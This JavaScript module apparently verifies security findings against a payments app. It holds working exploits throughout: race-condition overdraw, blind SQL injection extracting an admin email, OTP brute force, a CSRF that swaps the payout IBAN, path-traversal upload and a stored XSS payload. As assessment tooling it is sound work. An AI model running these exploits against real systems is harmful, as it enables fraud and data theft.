import { BASE, EVIL_ORIGIN, PEOPLE, PHONES, balance, http, otpFor, sendAndConfirm, startTransfer, token } from './lib.mjs';

export const findingsB = [
  {
    id: 'V16', title: 'Race: parallel confirms overdraw the wallet',
    async run() {
      const start = await balance('fatima');
      // Single-packet style: one transfer, the same valid OTP sent 15 times at once. Every request
      // passes the PENDING_OTP and balance checks before any of them writes.
      const id = await startTransfer('fatima', PHONES.ali, 9_000, 'race');
      const otp = await otpFor(PEOPLE.fatima, id);
      const t = await token('fatima');
      const results = await Promise.all(Array.from({ length: 15 }, () => http('POST', `/transfers/${id}/confirm`, { token: t, json: { otp } })));
      const end = await balance('fatima');
      const credits = (await http('GET', `/transactions/${id}`, { token: t })).body.transaction?.entries?.filter((e) => e.direction === 'CREDIT').length;
      return { exploited: end < start - 9_000, evidence: { startBalance: start, amount: 9_000, confirmStatuses: results.map((r) => r.status), endBalance: end, creditEntriesForOneTransfer: credits } };
    },
  },
  {
    id: 'V10', title: 'Blind SQL injection through the statement sort parameter',
    async run() {
      const t = await token('ayesha');
      const sleep = await http('GET', `/transactions?sort=${encodeURIComponent('(SELECT 1 FROM pg_sleep(2))')}`, { token: t });
      // Boolean oracle: the first row changes depending on a condition about another table.
      const order = async (cond) => {
        const s = `(CASE WHEN (${cond}) THEN le.amount ELSE -le.amount END)`;
        const r = await http('GET', `/transactions?sort=${encodeURIComponent(s)}&dir=DESC`, { token: t });
        return r.status === 200 ? r.body.transactions[0]?.id : `HTTP ${r.status}`;
      };
      const yes = await order('1=1');
      const no = await order('1=2');
      if (yes === no || typeof yes !== 'number') return { exploited: false, evidence: { sleepStatus: sleep.status, sleepMs: sleep.ms, trueFirstRow: yes, falseFirstRow: no } };
      let email = '';
      for (let pos = 1; pos <= 40; pos++) {
        let lo = 32, hi = 126;
        while (lo < hi) {
          const mid = (lo + hi) >> 1;
          (await order(`ascii(substr((SELECT email FROM users WHERE role='admin' LIMIT 1),${pos},1))>${mid}`)) === yes ? (lo = mid + 1) : (hi = mid);
        }
        if (lo === 32) break;
        email += String.fromCharCode(lo);
        if (!(await order(`length((SELECT email FROM users WHERE role='admin' LIMIT 1))>${pos}`) === yes)) break;
      }
      return { exploited: email.includes('@'), evidence: { sleepMs: sleep.ms, sleepStatus: sleep.status, extractedAdminEmail: email } };
    },
  },
  {
    id: 'V17', title: 'Repeated partial refunds exceed the payment',
    async run() {
      const t = await token('merchant');
      const p = (await http('GET', '/merchant/payments', { token: t })).body.payments?.find((x) => x.link.description.startsWith('Office catering'));
      if (!p) return { exploited: false, evidence: { error: 'seed payment not found' } };
      const before = await balance('ayesha');
      const statuses = [];
      for (let i = 0; i < 5; i++) statuses.push((await http('POST', `/merchant/payments/${p.id}/refunds`, { token: t, json: { amount: 9000, reason: 'partial' } })).status);
      const after = await balance('ayesha');
      return { exploited: after - before > Number(p.amount), evidence: { paymentAmount: p.amount, refundStatuses: statuses, customerGained: after - before } };
    },
  },
  {
    id: 'V07', title: 'Compliance approves a rejected transfer and one they receive',
    async run() {
      const officer = await token('compliance');
      // (a) state: seeded transfer #7 is PENDING_REVIEW. Reject it, then approve it.
      const rej = await http('POST', '/compliance/transfers/7/reject', { token: officer, json: { reason: 'Insufficient documents' } });
      const app = await http('POST', '/compliance/transfers/7/approve', { token: officer, json: {} });
      // (b) maker-checker: a held transfer to the officer, approved by the officer.
      const held = await sendAndConfirm('ayesha', PHONES.compliance, 101_000, 'Consultancy fee');
      const self = await http('POST', `/compliance/transfers/${held.id}/approve`, { token: officer, json: {} });
      return {
        exploited: app.body.transfer?.status === 'SETTLED' || self.body.transfer?.status === 'SETTLED',
        evidence: { rejectStatus: rej.status, approveAfterReject: { status: app.status, transfer: app.body.transfer?.status ?? app.body.error }, heldForOfficer: held.transfer?.status, officerApprovesOwn: { status: self.status, transfer: self.body.transfer?.status ?? self.body.error } },
      };
    },
  },
  {
    id: 'V18', title: 'Structuring: two PKR 99,000 transfers avoid review',
    async run() {
      const a = await sendAndConfirm('merchant', PHONES.usman, 99_000, 'Supplier payment 1/2');
      const b = await sendAndConfirm('merchant', PHONES.usman, 99_000, 'Supplier payment 2/2');
      const statuses = [a.transfer?.status ?? a.body.error, b.transfer?.status ?? b.body.error];
      return { exploited: statuses.every((s) => s === 'SETTLED'), evidence: { totalMoved: 198_000, threshold: 100_000, statuses } };
    },
  },
  {
    id: 'V04', title: 'Transfer OTP brute force (no attempt limit)',
    async run() {
      const id = await startTransfer('usman', PHONES.ali, 100, 'otp test');
      const t = await token('usman');
      const t0 = Date.now();
      const codes = new Map();
      for (let base = 0; base < 10_000; base += 200) {
        const batch = Array.from({ length: 200 }, (_, i) => String(base + i).padStart(4, '0'));
        const rs = await Promise.all(batch.map((otp) => http('POST', `/transfers/${id}/confirm`, { token: t, json: { otp } }).then((r) => [otp, r.status])));
        for (const [otp, s] of rs) codes.set(s, (codes.get(s) ?? 0) + 1);
        const hit = rs.find(([, s]) => s === 200);
        if (hit) return { exploited: true, evidence: { transferId: id, guessedOtp: hit[0], requests: base + 200, seconds: (Date.now() - t0) / 1000, statusCounts: Object.fromEntries(codes) } };
        if (rs.every(([, s]) => s === 429 || s === 410 || s === 409)) break;
      }
      return { exploited: false, evidence: { transferId: id, statusCounts: Object.fromEntries(codes), seconds: (Date.now() - t0) / 1000 } };
    },
  },
  {
    id: 'V15', title: 'KYC upload: HTML served from the app origin, path traversal',
    async run() {
      const t = await token('ali');
      const up = async (name, type, body) => {
        const f = new FormData();
        f.append('docType', 'UTILITY_BILL');
        f.append('cnicNumber', '37405-5678901-7');
        f.append('file', new Blob([body], { type }), name);
        return http('POST', '/kyc/documents', { token: t, form: f });
      };
      const html = await up('bill.html', 'image/png', '<script>alert(document.domain)</script>');
      const served = html.body.url ? await http('GET', html.body.url.replace('/api/v1', '')) : { status: 0, headers: {} };
      const trav = await up('../traversal-proof.txt', 'image/png', 'written outside the upload folder');
      return {
        exploited: html.status === 201 && /text\/html/.test(served.headers['content-type'] ?? ''),
        evidence: { htmlUpload: html.status, servedAt: html.body.url ?? null, servedContentType: served.headers['content-type'] ?? null, traversalUpload: trav.status, storedName: trav.body.document?.storedName ?? trav.body.error },
      };
    },
  },
  {
    id: 'V13', title: 'CSRF: cross-site form changes payout IBAN',
    async run() {
      const s = await http('POST', '/auth/login', { json: { identifier: PEOPLE.merchant, password: 'Finora@2026' } });
      const cookie = s.setCookie.map((c) => c.split(';')[0]).join('; ');
      const sameSite = s.setCookie.map((c) => /samesite=(\w+)/i.exec(c)?.[1]);
      const r = await http('POST', '/merchant/payout-account', {
        headers: { Cookie: cookie, Origin: EVIL_ORIGIN, 'Content-Type': 'application/x-www-form-urlencoded' },
        raw: '_method=PUT&payoutIban=PK00EVIL0000000000666666',
      });
      const iban = r.body.merchant?.payoutIban ?? null;
      // Restore so later steps (and the next run) use the real IBAN.
      if (iban) await http('PUT', '/merchant/payout-account', { token: s.body.accessToken, json: { payoutIban: 'PK36SCBL0000001123456702' } });
      return { exploited: iban === 'PK00EVIL0000000000666666', evidence: { cookieSameSite: sameSite, formPostStatus: r.status, ibanAfterCsrf: iban ?? r.body.error } };
    },
  },
  {
    id: 'V11', title: 'Stored XSS: memo markup reaches the compliance page unescaped',
    async run() {
      // The memo is data and is stored verbatim in both versions; what matters is how the
      // compliance page renders it. This check covers the server side (payload stored, CSP on the
      // page). Execution itself is proven in the browser by chain C1 (poc/c1-setup.mjs).
      const payload = '<img src=x onerror="document.title=\'XSS-\'+document.domain">';
      const id = await startTransfer('usman', PHONES.fatima, 50, payload);
      const r = await http('GET', `/transfers/${id}`, { token: await token('usman') });
      await http('POST', `/transfers/${id}/cancel`, { token: await token('usman') });
      const page = await http('GET', BASE.replace('/api/v1', '/compliance'));
      const csp = page.headers['content-security-policy'] ?? null;
      const scriptSrc = csp?.split(';').find((d) => d.trim().startsWith('script-src')) ?? '';
      const inlineBlocked = scriptSrc !== '' && !scriptSrc.includes('unsafe-inline');
      return { exploited: r.body.transfer?.memo === payload && !inlineBlocked, evidence: { storedMemo: r.body.transfer?.memo, pageCsp: csp, note: 'Browser proof: chain C1.' } };
    },
  },
];
